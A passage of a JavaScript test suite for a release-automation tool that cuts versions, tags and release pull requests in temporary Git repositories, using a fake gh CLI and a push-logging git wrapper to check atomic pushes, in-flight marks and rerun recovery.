      env: { GITHUB_RUN_ID: "4001", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.equal(repo.at("main"), landed);
    assert.equal(repo.at("app-docs@0.1.1^{commit}"), ciCommit);
    assert.match(
      again.stdout,
      /::warning::Tag app-docs@0\.1\.1 on origin does not point to/,
    );
  });

  test("a release that carries no unit a target publishes has no publish target", () => {
    const repo = repository();
    repo.change("app-docs", "patch", "Fix the docs.");
    const cut = repo.cut("direct");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(cut.outputs.release, "app-docs@0.1.1");
    const plan = releaseStarted(cut.outputs);
    assert.deepEqual(plan.targets, {});
    assert.deepEqual(plan.gates, [
      "all-smoked",
      "release-order",
      "release-complete",
    ]);
    assert.deepEqual(plan.workflows, {
      built: "release.yml",
      announced: "announce.yml",
    });
  });

  test("a release of both units is named by the first unit's tag", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "minor", "Document the fix.");
    const cut = repo.cut("direct");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.deepEqual(repo.tagsAt("main"), ["1.0.1", "app-docs@0.1.1"]);
    assert.equal(cut.outputs.release, "1.0.1");
    const plan = releaseStarted(cut.outputs);
    assert.deepEqual(
      plan.units.map(({ id }) => id),
      ["app", "app-docs"],
    );
    assert.deepEqual(Object.keys(plan.targets), ["github-release", "npm"]);
  });

  test("commits what the after-apply command changes with the version commit", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const cut = repo.cut("direct", {
      env: { AFTER_APPLY: "jq -r .version package.json > app.lock" },
    });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(
      ok("git", ["show", "main:app.lock"], { cwd: repo.origin }),
      "1.0.1",
    );
    assert.deepEqual(repo.tagsAt("main"), ["1.0.1"]);
  });

  test("cuts only at the tip of the default branch", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const stale = repo.checkout();
    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    const tip = repo.at("main");
    const cut = repo.cut("direct", { directory: stale });
    assert.equal(cut.status, 0, cut.stderr);
    assert.match(cut.stdout, /main has moved on/);
    assert.deepEqual(cut.outputs, {});
    assert.equal(repo.at("main"), tip);
    assert.deepEqual(repo.tagsAt("main"), []);
  });
});

describe("the cut on the release pull request route", () => {
  for (const markerMoved of [false, true]) {
    const cleanup = markerMoved
      ? "keeps a newer candidate marker"
      : "cleans up its candidate marker";
    test(`recovers a landed pull request after main advances and ${cleanup}`, () => {
      const repo = repository({
        requiresPullRequests: true,
        targets: serviceActionTargets,
      });
      repo.change("app", "patch", "Fix the app.");
      assert.equal(repo.cut("pull-request").outputs["pull-request"], "true");
      const candidate = repo.at(markerRef);
      const landed = landCandidate(repo);
      assert.notEqual(candidate, landed);

      const first = repo.cut("pull-request", {
        env: { ...loseAtomicPushResponse(repo), GITHUB_RUN_ID: "4001" },
      });
      assert.equal(first.status, 1, first.stdout + first.stderr);
      assert.match(first.stderr, /Connection lost after pushing the refs/);
      assert.deepEqual(first.outputs, {});
      assert.deepEqual(repo.tagsAt(landed), ["1.0.1"]);
      assert.equal(repo.at(markerRef), candidate);

      repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
      if (markerMoved) {
        repo.change("app", "patch", "Fix the app again.");
        assert.equal(repo.cut("pull-request").outputs["pull-request"], "true");
        assert.notEqual(repo.at(markerRef), candidate);
      }
      const tip = repo.at("main");
      const marker = repo.at(markerRef);
      const again = repo.cut("pull-request", {
        directory: repo.checkout(landed),
        env: { GITHUB_RUN_ID: "4001", GITHUB_RUN_ATTEMPT: "2" },
      });
      assert.equal(again.status, 0, again.stdout + again.stderr);
      assert.equal(again.outputs.release, "1.0.1");
      assert.equal(
        releaseStarted(again.outputs).targets[actionTarget].kind,
        actionTarget,
      );
      assert.equal(repo.at("main"), tip);
      if (markerMoved) {
        assert.equal(repo.at(markerRef), marker);
      } else {
        assert.equal(hasRef(repo, markerRef), false);
      }
    });
  }

  test("a release pull request rerun declines a record for a different version commit", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").outputs["pull-request"], "true");
    landCandidate(repo);
    const previous = repo.cut("pull-request", {
      env: { GITHUB_RUN_ID: "4001" },
    });
    assert.equal(previous.status, 0, previous.stdout + previous.stderr);
    assert.equal(previous.outputs.release, "1.0.1");
    ok("git", ["update-ref", cutRef("4002"), cutRef("4001")], {
      cwd: repo.origin,
    });

    repo.change("app", "patch", "Fix the app again.");
    assert.equal(repo.cut("pull-request").outputs["pull-request"], "true");
    const landed = landCandidate(repo);
    const first = repo.cut("pull-request", { env: { GITHUB_RUN_ID: "4002" } });
    assert.equal(first.status, 1, first.stdout + first.stderr);
    assert.match(first.stderr, /stale info/);
    assert.deepEqual(first.outputs, {});
    assert.equal(hasRef(repo, "refs/tags/1.0.2"), false);

    const again = repo.cut("pull-request", {
      directory: repo.checkout(landed),
      env: { GITHUB_RUN_ID: "4002", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.match(again.stdout, /::warning::The recorded cut .* does not match/);
    assert.equal(hasRef(repo, "refs/tags/1.0.2"), false);
  });

  test("a rerun after report acceptance and before record cleanup opens the release only once", async () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").status, 0);
    const landed = landCandidate(repo);
    const first = repo.cut("pull-request", { env: { GITHUB_RUN_ID: "4001" } });
    assert.equal(first.status, 0, first.stdout + first.stderr);
    assert.equal(first.outputs.release, "1.0.1");

    const service = new World({ tag: first.outputs.release });
    const send = (cut, attempt) =>
      service.send(
        service.fromWorkflow("ReleaseStarted", 4001, attempt, "version.yml", {
          body: { plan: releaseStarted(cut.outputs) },
        }),
      );
    assert.deepEqual(await send(first, 1), { outcome: "applied" });
    await service.deliver();
    const opened = await service.state();
    service.clock += 1_000;

    const again = repo.cut("pull-request", {
      directory: repo.checkout(landed),
      env: { GITHUB_RUN_ID: "4001", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, first.outputs);
    assert.deepEqual(await send(again, 2), {
      outcome: "ignored",
      reason: "the release has already started",
    });
    await service.deliver();
    assert.deepEqual(await service.state(), opened);
    assert.deepEqual(service.github.stepsDispatched(), ["built"]);
    assert.deepEqual(service.index.checkRuns, [9001]);

    const cleanup = deleteReportedCut(repo, "4001", again);
    assert.equal(cleanup.status, 0, cleanup.stdout + cleanup.stderr);
    assert.equal(hasRef(repo, cutRef("4001")), false);
  });

  test("keeps intentional-release/next one version commit ahead of the default branch", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "minor", "Add a feature.");
    const main = repo.at("main");
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(repo.at("main"), main);
    assert.equal(repo.at("intentional-release/next^"), main);
    assert.equal(repo.at(markerRef), repo.at("intentional-release/next"));
    assert.equal(
      repo.subject("intentional-release/next"),
      "chore(release): app 1.1.0",
    );
    assert.deepEqual(repo.tagsAt("intentional-release/next"), []);
    assert.equal(cut.outputs["pull-request"], "true");
    assert.equal(cut.outputs.base, main);
    assert.equal(cut.outputs.title, "chore(release): app 1.1.0");
    const body = readFileSync(cut.outputs["pull-request-body"], "utf8");
    assert.match(body, /^Merge this pull request when you want to release\./);
    assert.match(body, /### app 1\.1\.0\n\n### Features\n\n- Add a feature\./);
    assert.equal(cut.outputs.release, undefined);

    // A cut with nothing new leaves the branch as it is.
    const branch = repo.at("intentional-release/next");
    ok("git", ["update-ref", "-d", markerRef], { cwd: repo.origin });
    const again = repo.cut("pull-request");
    assert.equal(again.status, 0, again.stderr);
    assert.match(
      again.stdout,
      /intentional-release\/next already holds this release/,
    );
    assert.equal(repo.at("intentional-release/next"), branch);
    assert.equal(repo.at(markerRef), branch);
  });

  test("leaves intentional-release/next alone when the default branch moves during the cut", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    const other = repo.checkout();
    const cut = repo.cut("pull-request", {
      env: {
        AFTER_APPLY: `git -C '${other}' commit --quiet --allow-empty --message moved && git -C '${other}' push --quiet origin HEAD:main`,
      },
    });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.match(cut.stdout, /main has moved on/);
    assert.deepEqual(cut.outputs, {});
    assert.equal(
      run(
        "git",
        ["rev-parse", "--verify", "--quiet", "intentional-release/next"],
        {
          cwd: repo.origin,
        },
      ).status,
      1,
    );
  });

  test("does not overwrite a intentional-release/next that changed during the cut", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").status, 0);
    repo.change("app", "minor", "Add a feature.");
    // Someone pushes intentional-release/next while the next cut runs.
    const other = repo.checkout();
    const cut = repo.cut("pull-request", {
      env: {
        AFTER_APPLY: `git -C '${other}' commit --quiet --allow-empty --message by-hand && git -C '${other}' push --quiet --force origin HEAD:intentional-release/next`,
      },
    });
    assert.notEqual(cut.status, 0);
    assert.match(
      cut.stderr,
      /intentional-release\/next changed while this cut ran/,
    );
    assert.equal(cut.outputs["pull-request"], undefined);
    assert.equal(repo.subject("intentional-release/next"), "by-hand");
  });

  test("tags the merged release pull request, though the default branch moved meanwhile", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "minor", "Add a feature.");
    assert.equal(repo.cut("pull-request").status, 0);
    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    // A person merges the release pull request with a merge commit.
    const merge = repo.checkout();
    ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
      cwd: merge,
    });
    ok(
      "git",
      [
        "merge",
        "--quiet",
        "--no-ff",
        "FETCH_HEAD",
        "-m",
        "Merge intentional-release/next",
      ],
      {
        cwd: merge,
      },
    );
    ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: merge });

    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.deepEqual(repo.tagsAt("main"), ["1.1.0"]);
    assert.equal(cut.outputs.release, "1.1.0");
    releaseStarted(cut.outputs);
    const verified = JSON.parse(
      run("intentional", ["verify", "1.1.0", "--json"], {
        cwd: repo.checkout(),
      }).stdout,
    );
    assert.equal(verified.verified, true, JSON.stringify(verified));
    const again = repo.cut("pull-request");
    assert.deepEqual(again.outputs, {});
  });

  test("tags the commit that landed the release pull request, not a later one", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").status, 0);
    const merge = repo.checkout();
    ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
      cwd: merge,
    });
    ok(
      "git",
      [
        "merge",
        "--quiet",
        "--no-ff",
        "FETCH_HEAD",
        "-m",
        "Merge intentional-release/next",
      ],
      { cwd: merge },
    );
    ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: merge });
    const landed = repo.at("main");
    // A change with no intent lands before version.yml runs for the merge.
    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(repo.at("1.0.1^{commit}"), landed);
    assert.deepEqual(repo.tagsAt("main"), []);
    releaseStarted(cut.outputs);
    const verified = JSON.parse(
      run("intentional", ["verify", "1.0.1", "--json"], {
        cwd: repo.checkout(),
      }).stdout,
    );
    assert.equal(verified.verified, true, JSON.stringify(verified));
  });

  test("tags a squash-merged release pull request", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").status, 0);
    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    const merge = repo.checkout();
    ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
      cwd: merge,
    });
    ok("git", ["merge", "--quiet", "--squash", "FETCH_HEAD"], { cwd: merge });
    ok(
      "git",
      ["commit", "--quiet", "--message", "chore(release): app 1.0.1 (#7)"],
      {
        cwd: merge,
      },
    );
    ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: merge });
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.deepEqual(repo.tagsAt("main"), ["1.0.1"]);
    releaseStarted(cut.outputs);
  });

  test("folds a change that merged before the release pull request into it, and tags the merged fold", () => {
    const repo = repository({ requiresPullRequests: true });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").status, 0);
    // A change with an intent merges, and then the release pull request
    // merges before version.yml rebuilds it.
    repo.change("app", "minor", "Add a feature.");
    const merge = repo.checkout();
    ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
      cwd: merge,
    });
    ok(
      "git",
      [
        "merge",
        "--quiet",
        "--no-ff",
        "FETCH_HEAD",
        "-m",
        "Merge intentional-release/next",
      ],
      {
        cwd: merge,
      },
    );
    ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: merge });

    const fold = repo.cut("pull-request");
    assert.equal(fold.status, 0, fold.stdout + fold.stderr);
    assert.deepEqual(repo.tagsAt("main"), []);
    assert.equal(fold.outputs.release, undefined);
    assert.equal(fold.outputs.title, "chore(release): app 1.1.0");
    const body = readFileSync(fold.outputs["pull-request-body"], "utf8");
    assert.match(body, /- Add a feature\./);
    assert.match(body, /- Fix the app\./);

    // A person merges the rebuilt release pull request, and the next cut
    // tags the commit that landed it with the folded version.
    const again = repo.checkout();
    ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
      cwd: again,
    });
    ok(
      "git",
      [
        "merge",
        "--quiet",
        "--no-ff",
        "FETCH_HEAD",
        "-m",
        "Merge intentional-release/next",
      ],
      { cwd: again },
    );
    ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: again });
    const landed = repo.at("main");
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(cut.outputs.release, "1.1.0");
    assert.equal(repo.at("1.1.0^{commit}"), landed);
    assert.equal(
      run("git", ["rev-parse", "--verify", "--quiet", "refs/tags/1.0.1"], {
        cwd: repo.origin,
      }).status,
      1,
    );
    const plan = releaseStarted(cut.outputs);
    assert.deepEqual(plan.units, [
      { id: "app", version: "1.1.0", tag: "1.1.0" },
    ]);
    const verified = JSON.parse(
      run("intentional", ["verify", "1.1.0", "--json"], {
        cwd: repo.checkout(),
      }).stdout,
    );
    assert.equal(verified.verified, true, JSON.stringify(verified));
    const described = repo.describeRelease("1.1.0");
    assert.equal(described.status, 0, described.stdout + described.stderr);
    const notes = readFileSync(described.outputs.notes, "utf8");
    assert.match(notes, /- Add a feature\./);
    assert.match(notes, /- Fix the app\./);
  });
});

// The standalone chain's cut and start. Its records are custom refs, and the
// in-flight mark keeps one release in flight at a time.
const inFlightRef = "refs/heads/intentional-release/in-flight";
const cutRecordRef = (runId) => `refs/intentional-release/cut/${runId}`;
const claimRef = (sha) => `refs/intentional-release/claim/${sha}`;
const standaloneTargets = ["github-release"];
const standaloneActions = join(
  template,
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}",
);
const standaloneRepository = (options = {}) =>
  repository({ targets: standaloneTargets, ...options });

// A gh that answers the runs of the repository's workflows and the dispatch
// of release.yml, and records what it was asked and sent. It gives the pages
// of runs one after another when asked to --paginate, and the first page
// otherwise, as gh does; reply is the dispatch's reply, as text or as JSON.
const fakeGh = (repo, { runs = [], pages = [runs], reply = {}, fail } = {}) => {
  const bin = mkdtempSync(join(repo.root, "gh-"));
  const files = {
    log: join(bin, "log"),
    body: join(bin, "body.json"),
    pages: mkdtempSync(join(repo.root, "gh-pages-")),
    reply: join(bin, "reply.json"),
  };
  writeFileSync(files.log, "");
  pages.forEach((page, index) => {
    writeFileSync(
      join(files.pages, `page-${index + 1}.json`),
      JSON.stringify({ workflow_runs: page }),
    );
  });
  writeFileSync(
    files.reply,
    typeof reply === "string" ? reply : JSON.stringify(reply),
  );
  writeFileSync(
    join(bin, "gh"),
    `#!/usr/bin/env bash
printf '%s\\n' "$*" >>"$GH_LOG"
case " $* " in
  *" --method GET "*"/actions/runs "*)
    if [[ " $* " == *" --paginate "* ]]; then
      cat "$GH_PAGES"/page-*.json
    else
      cat "$GH_PAGES/page-1.json"
    fi
    ;;
  *"/actions/workflows/release.yml/dispatches "*)
    cat >"$GH_BODY"
    if [[ -n "\${GH_FAIL:-}" ]]; then
      echo "gh: $GH_FAIL" >&2
      exit 1
    fi
    cat "$GH_REPLY"
    ;;
  *) echo "unexpected gh $*" >&2; exit 2 ;;
esac
`,
    { mode: 0o755 },
  );
  return {
    bin,
    files,
    env: {
      PATH: `${bin}:${process.env.PATH}`,
      GH_LOG: files.log,
      GH_BODY: files.body,
      GH_PAGES: files.pages,
      GH_REPLY: files.reply,
      GH_FAIL: fail ?? "",
      GITHUB_REPOSITORY: "example/app",
    },
  };
};

// A run of the CI workflow, as GitHub lists it.
const ciRun = (id, head, status, conclusion, name = "CI") => ({
  id,
  name,
  head_sha: head,
  status,
  conclusion,
  created_at: `2026-12-15T10:00:${String(id % 60).padStart(2, "0")}Z`,
  html_url: `https://github.com/example/app/actions/runs/${id}`,
});

// A git that records the arguments of every push.
const logPushes = (repo) => {
  const bin = mkdtempSync(join(repo.root, "push-log-"));
  const log = join(bin, "pushes");
  writeFileSync(log, "");
  writeFileSync(
    join(bin, "git"),
    `#!/usr/bin/env bash
if [[ "$1" == push ]]; then
  printf '%s\\n' "$*" >>"$PUSH_LOG"
fi
exec "$REAL_GIT" "$@"
`,
    { mode: 0o755 },
  );
  return {
    log,
    env: {
      PATH: `${bin}:${process.env.PATH}`,
      REAL_GIT: ok("bash", ["-c", "command -v git"]),
      PUSH_LOG: log,
    },
  };
};

const recordMessage = (repo, ref) =>
  ok("git", ["show", "--no-patch", "--format=%B", ref], { cwd: repo.origin });

// Runs version.yml's start job's script in a checkout of the repository.
const startRelease = (repo, cut, runId, gh, env = {}) => {
  const summary = join(repo.root, `start-${runId}-${Math.random()}.md`);
  writeFileSync(summary, "");
  const result = run(
    "bash",
    [".github/actions/intentional-release/start/start.sh"],
    {
      cwd: repo.checkout(),
      env: {
        ...gh.env,
        GITHUB_RUN_ID: runId,
        GITHUB_STEP_SUMMARY: summary,
        RELEASE: cut.outputs.release,
        PLAN: cut.outputs.plan,
        CUT_RECORD: cut.outputs["cut-record"] ?? "",
        ...env,
      },
    },
  );
  return { ...result, summary: readFileSync(summary, "utf8") };
};

const summaryFile = (repo, name) => {
  const file = join(repo.root, `${name}.md`);
  writeFileSync(file, "");
  return file;
};

describe("the standalone chain's version.yml", () => {
  test("has the jobs cut and start, with exactly the permissions the design gives", () => {
    for (const requires_pull_requests of [false, true]) {
      const rendered = applied({
        release_model: intentionalModel,
        targets: ["github-release", "homebrew"],
        github_release_archives: [],
        github_release_builds: ["linux ubuntu-latest"],
        homebrew_tap: "example/homebrew-tap",
        requires_pull_requests,
      });
      actionlint(rendered.target);
      const workflow = readYamlFile(
        join(rendered.target, ".github/workflows/version.yml"),
      );
      assert.deepEqual(Object.keys(workflow.on).sort(), [
        "workflow_dispatch",
        "workflow_run",
      ]);
      assert.deepEqual(workflow.on.workflow_run.workflows, ["CI"]);
      assert.deepEqual(workflow.permissions, { contents: "read" });
      // A run for an older commit whose CI ended late waits behind the run
      // for the tip instead of replacing it.
      assert.deepEqual(workflow.concurrency, {
        group: "intentional-release-version",
        "cancel-in-progress": false,
        queue: "max",
      });
      assert.deepEqual(Object.keys(workflow.jobs), ["cut", "start"]);
      const { cut, start } = workflow.jobs;
      // A dispatch checks out the default branch's tip when its job starts,
      // not the commit the dispatch was sent at.
      const checkout = cut.steps.find(({ uses }) =>
        uses?.startsWith("actions/checkout@"),
      );
      assert.equal(
        checkout.with.ref,
        "$" +
          "{{ github.event.workflow_run.head_sha || github.event.repository.default_branch }}",
      );
      assert.deepEqual(cut.permissions, {
        actions: "read",
        contents: "write",
        ...(requires_pull_requests ? { "pull-requests": "write" } : {}),
      });
      assert.deepEqual(start.permissions, {
        actions: "write",
        contents: "write",
      });
      assert.match(cut.if, /github\.event_name == 'workflow_dispatch'/);
      assert.match(
        cut.if,
        /github\.ref == format\('refs\/heads\/\{0\}', github\.event\.repository\.default_branch\)/,
      );
      const step = cut.steps.find(({ id }) => id === "cut");
      assert.equal(step.uses, "./.github/actions/intentional-release/cut");
      assert.equal(step.with["ci-workflow"], "CI");
      assert.equal(
        step.with.route,
        requires_pull_requests ? "pull-request" : "direct",
      );
      assert.deepEqual(Object.keys(cut.outputs).sort(), [
        "cut-record",
        "plan",
        "release",
      ]);
      assert.equal(start.needs, "cut");
      assert.equal(start.if, "always() && needs.cut.outputs.release != ''");
      const starting = start.steps.at(-1);
      assert.equal(
        starting.run,
        "bash .github/actions/intentional-release/start/start.sh",
      );
      assert.deepEqual(Object.keys(starting.env).sort(), [
        "CUT_RECORD",
        "GH_TOKEN",
        "PLAN",
        "RELEASE",
      ]);
      const files = filesIn(rendered.target);
      for (const path of [
        "cut/cut.sh",
        "cut/action.yml",
        "cut/hooks.sh",
        "start/start.sh",
        "standalone-refs.sh",
      ]) {
        assert.equal(
          rendered.text(`.github/actions/intentional-release/${path}`),
          readFileSync(join(standaloneActions, path), "utf8"),
          path,
        );
      }
      ok(
        "shellcheck",
        files.filter(
          (path) =>
            path.startsWith(".github/actions/intentional-release/") &&
            path.endsWith(".sh"),
        ),
        { cwd: rendered.target },
      );
    }
  });
});

describe("the standalone cut", () => {
  test("pushes the version commit, its tags, the in-flight mark and its cut record in one atomic push", () => {
    const repo = standaloneRepository();
    repo.change("app", "minor", "Add a feature.");
    const checkout = repo.at("main");
    const pushes = logPushes(repo);
    const cut = repo.cut("direct", {
      env: { ...pushes.env, GITHUB_RUN_ID: "5001" },
    });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    const landed = repo.at("main");
    assert.equal(repo.at("main^1"), checkout);
    assert.equal(repo.subject("main"), "chore(release): app 1.1.0");
    assert.deepEqual(repo.tagsAt(landed), ["1.1.0"]);
    assert.equal(repo.at(inFlightRef), landed);
    const record = cutRecordRef("5001");
    assert.equal(cut.outputs["cut-record"], repo.at(record));
    assert.equal(ok("git", ["ls-tree", record], { cwd: repo.origin }), "");
    assert.equal(
      ok("git", ["rev-list", "--parents", "-n", "1", record], {
        cwd: repo.origin,
      }),
      repo.at(record),
    );
    assert.equal(
      recordMessage(repo, record),
      `Record release cut for workflow run 5001\n\n${landed} ${checkout}`,
    );
    const [push, ...others] = readFileSync(pushes.log, "utf8")
      .trim()
      .split("\n");
    assert.deepEqual(others, []);
    assert.match(push, /^push --atomic /);
    for (const ref of [
      "HEAD:refs/heads/main",
      `${landed}:${inFlightRef}`,
      `${repo.at(record)}:${record}`,
      "refs/tags/1.1.0",
      `--force-with-lease=${inFlightRef}:`,
      `--force-with-lease=${record}:`,
    ])
      assert.ok(push.split(" ").includes(ref), `${ref} in ${push}`);
    // The chain keeps no branch records and no anchors.
    assert.equal(
      ok("git", ["for-each-ref", "refs/heads/intentional-release/"], {
        cwd: repo.origin,
      }),
      `${landed} commit\t${inFlightRef}`,
    );

    assert.equal(cut.outputs.release, "1.1.0");
    const plan = JSON.parse(cut.outputs.plan);
    assert.equal(cut.outputs.plan, JSON.stringify(plan));
    assert.deepEqual(plan.units, [
      { id: "app", version: "1.1.0", tag: "1.1.0" },
    ]);
    assert.deepEqual(Object.keys(plan.targets), ["github-release"]);
    assert.equal(plan.workflows.built, "build.yml");
    for (const field of ["level", "gates", "approval"])
      assert.equal(Object.hasOwn(plan, field), false, field);
    assert.equal(cut.outputs.units, undefined);
    assert.equal(cut.outputs["event-body"], undefined);
  });

  test("tags nothing while a release is in flight, and names it and the run that claimed it", () => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    const first = repo.cut("direct", { env: { GITHUB_RUN_ID: "5002" } });
    assert.equal(first.status, 0, first.stdout + first.stderr);
    const released = repo.at("main");
    repo.change("app", "minor", "Add a feature.");
    const pending = repo.at("main");

    const unclaimed = summaryFile(repo, "unclaimed");
    const held = repo.cut("direct", {
      env: {
        GITHUB_RUN_ID: "5003",
        GITHUB_REPOSITORY: "example/app",
        GITHUB_STEP_SUMMARY: unclaimed,
      },
    });
    assert.equal(held.status, 0, held.stdout + held.stderr);
    assert.deepEqual(held.outputs, {});
    const said = readFileSync(unclaimed, "utf8");
    assert.match(said, /The release 1\.0\.1 is in flight/);
    assert.ok(said.includes(released), said);
    assert.match(
      said,
      /No run of release\.yml has claimed it yet: https:\/\/github\.com\/example\/app\/actions\/workflows\/release\.yml/,
    );
    assert.match(said, /tags nothing and leaves the pending intents/);
    assert.equal(repo.at("main"), pending);
    assert.deepEqual(repo.tagsAt("main"), []);
    assert.equal(repo.at(inFlightRef), released);
    assert.equal(hasRef(repo, cutRecordRef("5003")), false);
    const status = JSON.parse(
      ok("intentional", ["status", "--json"], { cwd: repo.checkout() }),
    );
    assert.equal(status.intents.length, 1);

    // The claim records its run's ID in its message, as the cut record does.
    const claimed = ok(
      "git",
      [
        "commit-tree",
        ok("git", ["mktree"], { cwd: repo.origin, input: "" }),
        "-m",
        "Claim the release for workflow run 777",
      ],
      { cwd: repo.origin },
    );
    ok("git", ["update-ref", claimRef(released), claimed], {
      cwd: repo.origin,
    });
    const claimedSummary = summaryFile(repo, "claimed");
    const again = repo.cut("direct", {
      env: {
        GITHUB_REPOSITORY: "example/app",
        GITHUB_STEP_SUMMARY: claimedSummary,
      },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.match(
      readFileSync(claimedSummary, "utf8"),
      /Its run is https:\/\/github\.com\/example\/app\/actions\/runs\/777\./,
    );
    assert.equal(repo.at("main"), pending);
  });

  test("lands nothing when the in-flight mark appears before its atomic push", () => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    const main = repo.at("main");
    const summary = summaryFile(repo, "raced");
    const cut = repo.cut("direct", {
      env: {
        ...raceCutPush(repo, "--atomic", inFlightRef, main),
        GITHUB_RUN_ID: "5004",
        GITHUB_STEP_SUMMARY: summary,
      },
    });
    assert.equal(cut.status, 1, cut.stdout + cut.stderr);
    assert.deepEqual(cut.outputs, {});
    assert.equal(repo.at("main"), main);
    assert.deepEqual(repo.tagsAt("main"), []);
    assert.equal(hasRef(repo, cutRecordRef("5004")), false);
    assert.match(
      readFileSync(summary, "utf8"),
      /conflicting branch in the Git error for intentional-release\/in-flight/,
    );
  });

  test("a rerun starts the release its lost push tagged, even after the default branch moved, and only while it is in flight", () => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "minor", "Document the fix.");
    const checkout = repo.at("main");
    const first = repo.cut("direct", {
      env: { ...loseAtomicPushResponse(repo), GITHUB_RUN_ID: "5005" },
    });
    assert.equal(first.status, 1, first.stdout + first.stderr);
    assert.deepEqual(first.outputs, {});
    const landed = repo.at("main");
    assert.equal(repo.at(inFlightRef), landed);
    const record = cutRecordRef("5005");

    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    const tip = repo.at("main");
    const rerun = (env = {}) =>
      repo.cut("direct", {
        directory: repo.checkout(checkout),
        env: {
          GITHUB_RUN_ID: "5005",
          GITHUB_RUN_ATTEMPT: "2",
          AFTER_APPLY: "exit 99",
          ...env,
        },
      });
    const again = rerun();
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.equal(again.outputs.release, "1.0.1");
    assert.equal(again.outputs["cut-record"], repo.at(record));
    assert.deepEqual(
      JSON.parse(again.outputs.plan).units.map(({ tag }) => tag),
      ["1.0.1", "app-docs@0.1.1"],
    );
    assert.equal(repo.at("main"), tip);

    // Once the release ends, its record starts nothing.
    ok("git", ["update-ref", "-d", inFlightRef], { cwd: repo.origin });
    const ended = summaryFile(repo, "ended");
    const late = rerun({ GITHUB_STEP_SUMMARY: ended });
    assert.equal(late.status, 0, late.stdout + late.stderr);
    assert.deepEqual(late.outputs, {});
    const said = readFileSync(ended, "utf8");
    assert.match(said, /intentional-release\/in-flight points to nothing/);
    assert.ok(said.includes(`git push origin :${record}`), said);
    assert.equal(hasRef(repo, record), true);
  });

  test("a dispatched run cuts only once CI's newest run for its commit succeeded", () => {
    const repo = standaloneRepository();
    repo.change("app", "patch", "Fix the app.");
    const head = repo.at("main");
    const dispatched = (pages) => {
      const gh = fakeGh(repo, { pages });
      const cut = repo.cut("direct", {
        env: {
          ...gh.env,
          GITHUB_EVENT_NAME: "workflow_dispatch",
          CI_WORKFLOW: "CI",
        },
      });
      assert.equal(cut.status, 0, cut.stdout + cut.stderr);
      const asked = readFileSync(gh.files.log, "utf8");
      for (const field of [
        "--paginate",
        "event=push",
        "branch=main",
        `head_sha=${head}`,
        "repos/example/app/actions/runs",
      ])
        assert.ok(asked.includes(field), `${field} in ${asked}`);
      return cut;
    };
    // GitHub lists the newest run first; the cut does not rely on the order.
    for (const [pages, said] of [
      [[[]], /CI has no run for a push of/],
      [
        [
          [
            ciRun(1, head, "completed", "success"),
            ciRun(2, head, "in_progress", null),
          ],
        ],
        /CI is in_progress for .*runs\/2\), so this run cuts nothing\. The run its success starts cuts\./,
      ],
      [
        [
          [
            ciRun(9, head, "queued", null),
            ciRun(8, head, "completed", "success"),
          ],
        ],
        /CI is queued for .*runs\/9\)/,
      ],
      [
